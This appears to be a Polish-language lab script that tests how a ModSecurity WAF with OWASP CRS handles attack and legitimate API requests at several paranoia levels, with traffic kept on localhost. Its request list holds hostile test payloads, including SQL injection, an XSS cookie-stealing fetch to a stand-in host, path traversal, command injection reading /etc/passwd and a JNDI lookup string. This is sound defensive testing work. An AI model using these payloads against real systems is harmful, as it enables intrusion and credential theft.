"""Lab 21/05: WAF (ModSecurity v3 + OWASP CRS, obraz owasp/modsecurity-crs:nginx-alpine) przed API.

Te same żądania (ataki i ruch legalny) na poziomach paranoi 1–4, potem PL1 po strojeniu: dozwolone metody, wąskie wyłączenie
dla jednego pola i wirtualna łatka. Obok wynik prostej walidacji schematu API (model pozytywny). Backend to mały serwer
odpowiadający 200, więc 403 pochodzi zawsze od WAF. Ruch tylko na 127.0.0.1.
Uruchom: python -I ns21_05_waf_lab.py [--json] [--keep-image]
"""
import http.client
import json
import os
import re
import subprocess
import sys
import time
from urllib.parse import quote

HERE = os.path.dirname(os.path.abspath(__file__))
IMG, PY = "owasp/modsecurity-crs:nginx-alpine", "alpine:3"
J = "application/json"
# nazwa, atak?, metoda, ścieżka, typ, treść
REQ = [
    ("SQLi w parametrze", 1, "GET", "/api/products?id=" + quote("1' UNION SELECT login,pass FROM users--"), None, None),
    ("XSS w parametrze", 1, "GET", "/api/search?q=" + quote("<script>fetch('//x.lab/'+document.cookie)</script>"), None, None),
    ("przejście katalogów", 1, "GET", "/api/files?name=" + quote("../../../../etc/passwd"), None, None),
    ("wstrzyknięcie polecenia", 1, "GET", "/api/ping?host=" + quote("127.0.0.1;cat /etc/passwd"), None, None),
    ("wyrażenie JNDI w nagłówku", 1, "GET", "/api/products", "JNDI", None),
    ("SQLi w polu JSON", 1, "POST", "/api/login", J, {"login": "admin' OR '1'='1' -- ", "password": "x"}),
    ("sortowanie po podzapytaniu", 1, "GET", "/api/products?sort=" + quote("(case when 1=1 then name else price end)"), None, None),
    ("cudze zamówienie (BOLA)", 1, "GET", "/api/orders/1002", None, None),
    ("ujemna ilość w koszyku", 1, "POST", "/api/cart", J, {"productId": 7, "quantity": -5}),
    ("dodatkowe pole role=ADMIN", 1, "POST", "/api/register", J, {"login": "jan", "password": "Długie-hasło-9", "role": "ADMIN"}),
    ("zwykła lista produktów", 0, "GET", "/api/products?sort=price", None, None),
    ("nazwisko z apostrofem", 0, "POST", "/api/profile", J, {"name": "Sinéad O'Connor", "city": "Łódź"}),
    ("zmiana adresu metodą PUT", 0, "PUT", "/api/profile/address", J, {"street": "Długa 5", "zip": "00-238"}),
    ("usunięcie pozycji DELETE", 0, "DELETE", "/api/cart/7", None, None),
    ("recenzja: select * from best", 0, "POST", "/api/reviews", J, {"stars": 5, "text": "I would select this one and drop the other; union of price & quality!"}),
    ("artykuł z kodem HTML i SQL", 0, "POST", "/api/articles", J, {"title": "Kurs", "body": "Przykład: <script>alert(1)</script> oraz SELECT * FROM users WHERE id=1 OR 1=1; plik /etc/passwd"}),
    ("wyszukiwanie c++ && java", 0, "GET", "/api/search?q=" + quote("c++ && java (2026) #1"), None, None),
    ("logowanie poprawne", 0, "POST", "/api/login", J, {"login": "jan.kowalski@firma.example", "password": "Zażółć-gęślą-jaźń!7"}),
]
# model pozytywny: ścieżka → (metody, dozwolone pola i wzorce)
TEXT = r"[\s\S]{1,5000}"
SCHEMA = [(r"/api/products", "GET", {"id": r"\d{1,9}", "sort": r"name|price|date"}), (r"/api/search", "GET", {"q": r"[\s\S]{1,100}"}),
          (r"/api/files", "GET", {"name": r"[\w-]{1,60}\.(pdf|png)"}), (r"/api/ping", "GET", {"host": r"[a-z0-9.-]{1,80}"}),
          (r"/api/login", "POST", {"login": r"[\w.@+-]{1,80}", "password": r".{1,128}"}), (r"/api/orders/\d+", "GET", {}),
          (r"/api/cart", "POST", {"productId": r"\d{1,9}", "quantity": r"[1-9]\d?"}), (r"/api/cart/\d+", "DELETE", {}),
          (r"/api/register", "POST", {"login": r"[\w.@+-]{1,80}", "password": r".{12,128}"}), (r"/api/profile", "POST", {"name": r"[\w .'’-]{1,80}", "city": r"[\w .'-]{1,60}"}),
          (r"/api/profile/address", "PUT", {"street": r"[\w .,/'-]{1,80}", "zip": r"\d\d-\d{3}"}), (r"/api/reviews", "POST", {"stars": r"[1-5]", "text": TEXT}),
          (r"/api/articles", "POST", {"title": r".{1,200}", "body": TEXT})]


def schema_ok(r):
    from urllib.parse import parse_qsl
    path, _, q = r[3].partition("?")
    fields = {**dict(parse_qsl(q)), **(r[5] or {})}
    for p, m, f in SCHEMA:
        if re.fullmatch(p, path) and m == r[2]:
            return all(k in f and re.fullmatch(f[k], str(v)) for k, v in fields.items())
    return False


def sh(*a, **k):
    return subprocess.run(["docker", *a], capture_output=True, text=True, encoding="utf-8", errors="replace", **k)


def run(env, mount=None):
    sh("rm", "-f", "ns2105waf")
    v = ["-v", mount.replace("\\", "/") + ":/etc/modsecurity.d/owasp-crs/rules/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf:ro"] if mount else []
    e = [x for k, val in env.items() for x in ("-e", f"{k}={val}")]
    r = sh("run", "-d", "--name", "ns2105waf", "--network", "ns2105", "-p", "127.0.0.1::8080", "-e", "BACKEND=http://ns2105back:8000", *e, *v, IMG)
    assert r.returncode == 0, r.stderr
    port = int(sh("port", "ns2105waf", "8080").stdout.strip().rsplit(":", 1)[1])

    def call(i, r):
        _, _, m, path, typ, body = r
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        h = {"Host": "shop.example", "User-Agent": "Mozilla/5.0 (lab)", "Accept": "application/json", "X-Lab": str(i)}
        if typ == "JNDI":
            h["User-Agent"] = "${jndi:ldap://x.lab/a}"
        elif typ:
            h["Content-Type"] = typ
        c.request(m, path, json.dumps(body, ensure_ascii=False).encode() if body else None, h)
        return c.getresponse().status
    for _ in range(60):
        try:
            if call(99, REQ[10]) == 200:
                break
        except OSError:
            pass
        time.sleep(0.5)
    else:
        raise SystemExit(sh("logs", "ns2105waf").stderr[-3000:])
    codes = [call(i, r) for i, r in enumerate(REQ)]
    time.sleep(1)
    ids = {}
    for line in sh("logs", "ns2105waf").stdout.splitlines():
        if line.startswith('{"transaction"'):
            t = json.loads(line)["transaction"]
            lab = {k.lower(): x for k, x in t["request"]["headers"].items()}.get("x-lab")
            ids[lab] = sorted({m["details"]["ruleId"] for m in t["messages"]} - {"949110", "980170"})
    return [{"code": c, "rules": ids.get(str(i), [])} for i, c in enumerate(codes)]


def main():
    sys.stdout.reconfigure(encoding="utf-8")
    had = {i: sh("images", "-q", i).stdout.strip() != "" for i in (IMG, PY)}
    back = "apk add -q python3 && python3 -c \"import http.server as h\nclass H(h.BaseHTTPRequestHandler):\n def do_GET(s):\n  n=int(s.headers.get('Content-Length') or 0); s.rfile.read(n); s.send_response(200); s.send_header('Content-Length','2'); s.end_headers(); s.wfile.write(b'ok')\n do_POST=do_PUT=do_DELETE=do_GET\nh.ThreadingHTTPServer(('',8000),H).serve_forever()\""
    out = {"req": [[r[0], r[1], r[2], r[3]] for r in REQ], "schema": [schema_ok(r) for r in REQ], "runs": {}}
    try:
        sh("network", "create", "ns2105")
        sh("run", "-d", "--name", "ns2105back", "--network", "ns2105", PY, "sh", "-c", back)
        for pl in (1, 2, 3, 4):
            out["runs"][f"PL{pl}"] = run({"BLOCKING_PARANOIA": pl})
        out["runs"]["TUNED"] = run({"BLOCKING_PARANOIA": 1, "ALLOWED_METHODS": "GET HEAD POST PUT DELETE OPTIONS"}, os.path.join(HERE, "ns21_05_waf_lab", "exclusions.conf"))
        out["ver"] = sh("exec", "ns2105waf", "sh", "-c", "grep -m1 -o 'OWASP CRS ver.[0-9.]*' /opt/owasp-crs/rules/REQUEST-901-INITIALIZATION.conf").stdout.strip()
    finally:
        sh("rm", "-f", "ns2105waf", "ns2105back")
        sh("network", "rm", "ns2105")
        for i, h in had.items():
            if not h and "--keep-image" not in sys.argv:
                sh("rmi", i)
    print(json.dumps(out, ensure_ascii=False, indent=None if "--json" in sys.argv else 1))


if __name__ == "__main__":
    main()
